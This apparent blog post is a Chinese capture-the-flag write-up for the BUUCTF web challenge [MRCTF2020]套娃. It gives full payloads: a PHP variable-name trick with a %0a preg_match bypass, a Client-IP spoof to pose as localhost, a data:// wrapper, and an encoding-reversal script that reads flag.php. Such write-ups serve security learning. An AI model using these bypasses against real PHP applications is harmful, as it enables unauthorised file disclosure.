---
title: "[MRCTF2020]套娃"
category: "笔记"
date: "2024-05-30T03:45:00+08:00"
slug: "buu-mrctf2020-taowa"
excerpt: "考点：rce，php变量名称传参特性。题目开启之后，通过查看页面源代码可以得到一些代码 这里可以看到要求我们传的参为b\\ u\\ p\\ t但是在代码中被禁用了，这里考到了变量名称的php特性，从…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/hero-poems.webp"
cardPosition: "50% 50%"
---

## 考点：rce，php变量名称传参特性

题目开启之后，通过查看页面源代码可以得到一些代码

![](/assets/legacy/e62ef15a8c39.webp)

这里可以看到要求我们传的参为b\_u\_p\_t但是在代码中被禁用了，这里考到了变量名称的php特性，从php官网可以看到

![](/assets/legacy/9e638d3b64c3.webp)

变量名称解决了之后我们可以看到下方有preg\_match函数，但是是单行匹配所以我们%0a直接绕过

```
第一层payload:?b.u.p.t=23333%0a
```

![](/assets/legacy/09a9704c16f8.webp)

进入第二层

![](/assets/legacy/5cdd71c07173.webp)

有js代码，直接放到控制台里跑

![](/assets/legacy/cc9cba49654d.webp)

随便传入一个值进去就可以看到源码了

```php
 <?php
error_reporting(0);
include 'takeip.php';
ini_set('open_basedir','.');
include 'flag.php';

if(isset($_POST['Merak'])){
    highlight_file(__FILE__);
    die();
}

function change($v){
    $v = base64_decode($v);
    $re = '';
    for($i=0;$i<strlen($v);$i++){
        $re .= chr ( ord ($v[$i]) + $i*2 );
    }
    return $re;
}
echo 'Local access only!'."<br/>";
$ip = getIp();
if($ip!='127.0.0.1')
echo "Sorry,you don't have permission!  Your ip is :".$ip;
if($ip === '127.0.0.1' && file_get_contents($_GET['2333']) === 'todat is a happy day' ){
echo "Your REQUEST is:".change($_GET['file']);
echo file_get_contents(change($_GET['file'])); }
?>
```

这里一共有三层判断，第一层判断ip是否为127.0.0.1 client-ip传入即可
第二层是判断2333文件中的内容是否为todat is a happy day
直接用data伪协议写入，但是要注意url中不能出现空格所以要用%20写入
第三层就是对file的构造我们只需要按照他的编码程序进行反编码即可，就是在原先代码的基础上每个字母位加两个单位

```php
<?php
$v="flag.php";
$re='';
for($i=0;$i<strlen($v);$i++)
{
    $re.=chr(ord($v[$i])-$i*2);
}
$v1=base64_encode($re);
echo $v1;
?>
ZmpdYSZmXGI=
```

最终的payload为

```
?2333=data://text/plain,todat%20is%20a%20happy%20day&file=ZmpdYSZmXGI=
```

![](/assets/legacy/c44e17b9954a.webp)
